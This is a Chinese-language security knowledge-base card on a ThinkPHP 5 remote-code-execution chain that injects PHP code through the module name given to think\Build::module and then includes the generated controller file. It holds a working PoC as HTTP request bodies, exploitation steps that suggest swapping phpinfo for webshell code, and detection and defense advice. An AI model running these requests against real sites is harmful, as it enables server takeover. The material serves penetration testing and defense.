---
id: web-php-framework-thinkphp-build-module-name-code-injection-controller-include
title: ThinkPHP 5 think\Build::module 模块名代码注入：get[]=test;phpinfo();// 写出的 controller/Index.php 首行被拼成可执行 PHP，再用 __include_file 包含执行
type: scenario
domain: web
path: web/php/framework
technique: thinkphp-build-module-name-code-injection-controller-include
tags:
- php
- thinkphp
- rce
- code-injection
- file-write
- file-inclusion
- module-build
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V956
  verified_at: '2026-11-18T06:24:00+08:00'
  notes: 已对照原文与图 08-11 核对：08 生成 application\111\controller\Index.php、09 模块名注入请求、10 生成文件首行 namespace app\test;phpinfo();//\controller;、11 用 __include_file 包含 application\test;phpinfo();\controller\index.php 回显 PHP 5.4.45 phpinfo。TP5.0.13 Build::buildController 的 namespace=APP_NAMESPACE\module\controller 模板与图一致，模块名尾部 // 注释模板残留，PoC 正确。目标 application/public 不可写导致失败为原文明确，confidence medium 合理。dedup：与 parse-module-class 任意类调用根因/sink 不同，与 __include_file 上传 txt 卡同原语不同 sink，均非同一条链；dup-scan 无本篇 pair。版本：原文仅本地/目标环境 TP5.0.13，未给受影响区间，已 clear。未验证点：目标站未打通（原文），PoC 未本机复跑。
url: /docs/web/php/framework/web-php-framework-thinkphp-build-module-name-code-injection-controller-include/
draft: false
kb_aliases:
- TP5 Build::module getshell
- 创建模块注入
- namespace 代码注入
- thinkphp 模块名可控
- application 可写 getshell
---

## 一句话结论

ThinkPHP 5 内置脚手架方法 `think\Build::module` 会用外部传入的模块名创建模块目录并生成 `controller/Index.php`，生成模板把模块名原样拼进 `namespace app\<模块名>\controller;`；把模块名填成 `test;phpinfo();//` 时，生成文件首行变成 `namespace app\test;phpinfo();//\controller;`（`;` 结束 namespace、`//` 注释掉模板尾部），再用 `_method=__construct&filter[]=think\__include_file` 包含该文件即可执行任意 PHP。前提是应用目录可写。

## 原理

- **入口原语**：TP5 `_method=__construct` 允许用 POST 数组覆写 Request 属性，`filter[]=think\Build::module` 时框架对被控参数执行 `call_user_func('think\Build::module', $value)`；`get[]` 即模块名。
- **Build::module 的脚手架行为**：该方法用于快速创建新模块，会在 `APP_PATH . <模块名>` 下建立目录并写入控制器模板文件 `controller/Index.php`，模板首行是 `namespace app\<模块名>\controller;`，模块名未做任何过滤/转义。
- **代码注入**：模块名 `test;phpinfo();//` 使生成文件首行为 `namespace app\test;phpinfo();//\controller;`——`namespace app\test;` 是合法命名空间声明，随后 `phpinfo();` 成为可执行语句，`//` 把模板残留的 `\controller;` 注释掉，整份文件语法合法；include 时 `phpinfo()` 执行。
- **写入路径**：拼接 `APP_PATH . <模块名> . '/controller/index.php'`，模块名尾部的 `/` 作为路径分隔符被归一化，实际落盘为 `application/<模块名去斜杠>/controller/index.php`（案例 Windows：`application\test;phpinfo();\controller\index.php`）。
- **失败条件**：若 `application`（及 `public`）目录对 Web 用户不可写，模块目录/文件创建失败，该链在目标上不可用（原文目标即因 application 与 public 均不可写而未打通，只在本地 TP5.0.13 复现成功）。

## 触发条件

- ThinkPHP 5.x 且 `_method=__construct` 过滤器注入可用（未修复、无相关 WAF）。
- Web 进程对 `application` 目录（模块创建位置）可写，能生成模块目录与控制器文件。
- 生成的 index.php 可被读取/包含：`think\__include_file` 原语可用且无 open_basedir 限制，或可经模块路由访问到该控制器。
- 项目未限制/删除 `think\Build` 类（部分生产环境会在部署后移除脚手架或限制模块目录权限）。

## 利用步骤

1. 先创建普通模块确认方法可用：`_method=__construct&method=GET&server[]=1&filter[]=think\Build::module&get[]=111`，检查 `application/111/controller/Index.php` 是否生成（原文本地创建 111 模块成功）。
2. 注入模块名：`get[]=test;phpinfo();//`，生成文件首行变为 `namespace app\test;phpinfo();//\controller;`。
3. 用文件包含原语包含生成文件：`get[]=<WEBROOT>/application/test;phpinfo();/controller/index.php`，`phpinfo()` 执行（原文本地回显 PHP5.4.45 的 PHPINFO）。
4. 替换注入代码为写马/命令执行语句（需注意路径中的 `;`、`//` 等字符在文件系统与 URL 编码上的处理），或把注入文件名改为指向 Web 可访问目录以直接访问执行。
5. 若目标目录不可写或模块目录受限，放弃该链，改用日志包含等不落盘写入的路径。

## PoC

```text
# 1) 创建模块并注入模块名（模块名尾部的 // 用于注释模板中的 \controller;）
POST /thinkphp_5.0.13_core/public/ HTTP/1.1
Content-Type: application/x-www-form-urlencoded

_method=__construct&method=GET&server[]=1&filter[]=think\Build::module&get[]=test;phpinfo();//

# 2) 包含生成文件执行
_method=__construct&method=get&filter[]=think\__include_file&server[]=phpinfo&get[]=C:\phpStudy\WWW\thinkphp_5.0.13_core\application\test;phpinfo();\controller\index.php
```

生成的控制器文件开头（案例实际内容）：

```php
<?php
namespace app\test;phpinfo();//\controller;

class Index
{
    public function index()
    {
        return '...';
    }
}
```

## 变体与关联

- 变体：`think\Build` 的其它生成方法（如创建控制器/模型的脚手架方法）若同样把外部名称拼进生成代码，也可作为同类的模板注入点，需按版本源码确认。
- 关联：[[web-php-file-inclusion-thinkphp-include-file-upload-txt-include-write-shell]] 与 [[web-php-file-inclusion-thinkphp5-custom-log-path-bind-module-log-include]] 使用同一 `think\__include_file` 包含原语，但 sink 分别是上传 txt 与日志；本卡 sink 是 Build::module 写出的 PHP 文件。
- 关联：[[web-php-framework-thinkphp5x-parse-module-class-arbitrary-class-call]] 是 TP5 任意类/方法调用的另一条路径，可调用的类方法范围更广；本卡是其可到达的一个具体危险方法。
- 边界：application 目录不可写、Build 类被移除、`_method` 动态调用被修复、open_basedir 限制包含、文件名中的特殊字符被上传/路由层过滤时链失效。

## 检测与防御

- 检测：请求出现 `_method=__construct` 与 `filter[]=think\Build::module`；`get[]` 值含 `;`、`//`、`namespace`、`phpinfo` 等代码特征；`application` 下出现名称含分号/斜杠/反斜杠的异常模块目录；生成文件被随后包含访问的时序。
- 防御：升级 ThinkPHP 修复 `_method` 动态调用问题；生产环境移除/禁用 `think\Build` 脚手架并限制其调用；`application` 目录设为 Web 进程只读（或部署时固化权限）；对模块名做严格 `[a-zA-Z0-9_]` 白名单；日志/模块目录加 open_basedir 限制防止被包含。
